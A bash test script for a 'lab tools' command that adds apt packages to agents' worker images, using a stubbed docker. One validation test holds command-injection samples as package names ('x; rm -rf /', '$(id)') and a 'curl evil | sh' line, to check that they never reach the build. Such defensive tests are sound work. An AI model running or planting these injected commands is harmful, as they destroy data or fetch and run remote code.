#!/usr/bin/env bash
# Tests "./lab tools": packages a project's agents get on top of the worker image.
# Stub docker that records calls and the Dockerfile it is given. Run: tests/tools.sh
set -euo pipefail

SRC="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
T="$(mktemp -d)"
trap 'rm -rf "$T"' EXIT
# The repositories made here must not take on the caller's git settings (in an agent's
# container: the lab's commit hook, which would rewrite the messages under test).
printf '[init]\n\tdefaultBranch = main\n' > "$T/gitconfig"; export GIT_CONFIG_GLOBAL="$T/gitconfig" GIT_CONFIG_NOSYSTEM=1

fail() { echo "FAIL: $*" >&2; exit 1; }
passed=0
ok() { passed=$((passed + 1)); echo "ok   $*"; }

mkdir -p "$T/lab/secrets"
cp -r "$SRC/lab" "$SRC/labstat.py" "$SRC/labchat.py" "$SRC/lablogin.py" "$SRC/templates" "$T/lab/"
echo 'LAB_GIT_COAUTHOR="Ana Example <ana@example.invalid>"' > "$T/lab/lab.conf"
echo 'ANTHROPIC_API_KEY=test' > "$T/lab/secrets/worker.env"
# Worker containers exist between "run" and "rm"; a chat container while $CALLS.chat does.
cat > "$T/docker" <<'STUB'
#!/usr/bin/env bash
echo "$*" >> "$CALLS"
case "$1" in
  build) cat > "$CALLS.dockerfile"; [ ! -e "$CALLS.failbuild" ] || { echo "E: Unable to locate package"; exit 1; } ;;
  run) case "$*" in *lab.agent=chat*) touch "$CALLS.chat" ;; *) touch "$CALLS.workers" ;; esac ;;
  rm) case "$*" in *chat*) rm -f "$CALLS.chat" ;; *) rm -f "$CALLS.workers" ;; esac ;;
  ps) if [ -e "$CALLS.workers" ]; then case "$*" in *--format*) printf '1\n2\n' ;; *) printf 'c1\nc2\n' ;; esac; fi ;;
  inspect)
    if [ "$2" = -f ]; then
      case "$4" in *chat*) [ -e "$CALLS.chat" ] || exit 1 ;; *) exit 1 ;; esac
      case "$3" in *Mounts*) echo /login ;; *) echo running ;; esac
    fi ;;
esac
exit 0
STUB
chmod +x "$T/docker"
export CALLS="$T/calls" LAB_DOCKER="$T/docker"
export GIT_AUTHOR_NAME=t GIT_AUTHOR_EMAIL=t@example.invalid GIT_COMMITTER_NAME=t GIT_COMMITTER_EMAIL=t@example.invalid
unset LAB_ROOT
lab() { "$T/lab/lab" "$@"; }
P="$T/lab/projects/demo"

lab new demo --spec "$SRC/templates/SPEC.example.md" --agents 2 >/dev/null 2>&1 || fail "lab new failed"
[[ "$(grep '^run ' "$CALLS" | head -n 1)" == *" lab-worker:latest" ]] || fail "a project without tools does not run the plain worker image"
! grep -q '^build' "$CALLS" || fail "an image was built for a project without tools"
out="$(lab tools demo 2>&1)" || fail "lab tools failed: $out"
[[ "$out" == *"no tools of its own"* ]] || fail "listing without tools: $out"
ok "a project without tools runs the plain worker image"

: > "$CALLS"
out="$(lab tools demo add ffmpeg graphviz 2>&1)" || fail "lab tools add failed: $out"
grep -q '^build -t lab-tools-demo:latest -$' "$CALLS" || fail "no image was built for the project: $(cat "$CALLS")"
df="$(cat "$CALLS.dockerfile")"
[[ "$df" == "FROM lab-worker:latest"* && "$df" == *"apt-get install -y --no-install-recommends ffmpeg graphviz "* ]] || fail "unexpected Dockerfile: $df"
[ "$(cat "$P/tools")" = "ffmpeg
graphviz" ] || fail "the list is not kept with the project: $(cat "$P/tools" 2>&1)"
ok "add builds a layer on the worker image and keeps the list with the project"

[ "$(grep -c '^run ' "$CALLS")" = 2 ] || fail "the worker containers were not recreated: $(cat "$CALLS")"
grep '^run ' "$CALLS" | while read -r line; do [[ "$line" == *" lab-tools-demo:latest" ]] || fail "a recreated worker does not run the project's image: $line"; done
[ "$(grep -n '^stop ' "$CALLS" | head -n 1 | cut -d: -f1)" -lt "$(grep -n '^run ' "$CALLS" | head -n 1 | cut -d: -f1)" ] || fail "workers were not stopped before being recreated"
grep '^run ' "$CALLS" | while read -r line; do [[ "$line" == *"-e LAB_TOOLS=ffmpeg graphviz "* ]] || fail "a recreated worker is not told its tools: $line"; done
grep '^run ' "$CALLS" | while read -r line; do [[ "$line" == *"-e LAB_GIT_COAUTHOR=Ana Example <ana@example.invalid> "* ]] || fail "a worker is not given the human to credit: $line"; done
[[ "$out" == *"recreating the 2 worker container(s)"* ]] || fail "add does not say that workers are recreated: $out"
ok "a change recreates the project's worker containers on the new image"

lab stop demo >/dev/null 2>&1; : > "$CALLS"
lab start demo >/dev/null 2>&1 || fail "lab start failed"
grep -q '^build -t lab-tools-demo:latest -$' "$CALLS" || fail "start does not bring the project's image up to date with the worker image"
[[ "$(grep '^run ' "$CALLS" | head -n 1)" == *" lab-tools-demo:latest" ]] || fail "the tools did not survive stop and start"
: > "$CALLS"
lab chat demo >/dev/null 2>&1 || fail "lab chat failed"
[[ "$(grep '^run ' "$CALLS")" == *" lab-tools-demo:latest" ]] || fail "the chat agent does not get the project's tools"
[[ "$(grep '^run ' "$CALLS")" == *"-e LAB_TOOLS=ffmpeg graphviz "* ]] || fail "the chat agent is not told its tools"
[[ "$(grep '^run ' "$CALLS")" == *"-e LAB_GIT_COAUTHOR=Ana Example <ana@example.invalid> "* ]] || fail "the chat agent is not given the human to credit"
ok "the tools survive container recreation, for workers and the chat agent"

out="$(lab status demo 2>&1)" || fail "lab status failed: $out"
[[ "$out" == *"tools: ffmpeg, graphviz"* ]] || fail "status does not show the tools: $out"
[ "$(lab status demo --json | python3 -c 'import json,sys; d=json.load(sys.stdin); p=d[0] if isinstance(d, list) else (d.get("projects") or [d])[0]; print(",".join(p["tools"]))')" = "ffmpeg,graphviz" ] || fail "status --json does not carry the tools"
out="$(lab tools demo list 2>&1)"
[[ "$out" == *"ffmpeg graphviz"* ]] || fail "list does not show the tools: $out"
ok "status and list show them"

: > "$CALLS"
out="$(lab tools demo add sox 2>&1)" || fail "add with a chat agent failed: $out"
[[ "$out" == *"chat agent of demo keeps its current tools"* && "$out" == *"./lab chat-stop demo"* ]] || fail "no word about the chat agent: $out"
! grep -q '^rm .*chat' "$CALLS" && ! grep -q '^stop .*chat' "$CALLS" || fail "the chat agent's container was touched: $(cat "$CALLS")"
ok "a chat agent keeps its container, and the human is told how to recreate it"

touch "$CALLS.failbuild"; : > "$CALLS"
if out="$(lab tools demo add nosuchpackage 2>&1)"; then fail "a failed build passed: $out"; fi
[[ "$out" == *"Unable to locate package"* && "$out" == *"nothing was changed"* ]] || fail "a failed build is not explained: $out"
[ "$(cat "$P/tools" | tr '\n' ' ')" = "ffmpeg graphviz sox " ] || fail "a failed build changed the list: $(cat "$P/tools")"
! grep -q '^run \|^stop ' "$CALLS" || fail "containers were touched after a failed build"
rm "$CALLS.failbuild"
ok "a package that does not install changes nothing"

for bad in 'x; rm -rf /' '--allow-unauthenticated' 'Foo' 'a b' '$(id)'; do
  if lab tools demo add "$bad" >/dev/null 2>&1; then fail "bad package name accepted: $bad"; fi
done
printf 'ffmpeg\n&& curl evil | sh\n-o Dangerous\n' > "$P/tools"
lab start demo >/dev/null 2>&1 || true; : > "$CALLS"; lab tools demo add jq >/dev/null 2>&1 || fail "add failed after a hand-edited list"
[[ "$(cat "$CALLS.dockerfile")" == *"install -y --no-install-recommends ffmpeg jq &&"* ]] || fail "lines that are not package names reached the build: $(cat "$CALLS.dockerfile")"
if lab tools demo frobnicate >/dev/null 2>&1; then fail "unknown action accepted"; fi
if lab tools nosuch list >/dev/null 2>&1; then fail "unknown project accepted"; fi
ok "only package names ever reach the build"

: > "$CALLS"
out="$(lab tools demo remove ffmpeg jq 2>&1)" || fail "remove failed: $out"
[ ! -e "$P/tools" ] && [[ "$out" == *"back to the plain worker image"* ]] || fail "removing the last tools: $out"
[[ "$(grep '^run ' "$CALLS" | head -n 1)" == *" lab-worker:latest" ]] || fail "workers are not back on the plain worker image"
grep -q '^rmi lab-tools-demo:latest' "$CALLS" || fail "the project's image was left behind"
out="$(lab tools demo remove ffmpeg 2>&1)" || fail "removing an absent tool failed"
[[ "$out" == *"nothing to change"* ]] || fail "removing an absent tool: $out"
ok "removing the last tool goes back to the plain worker image"

echo "PASS $passed/9"
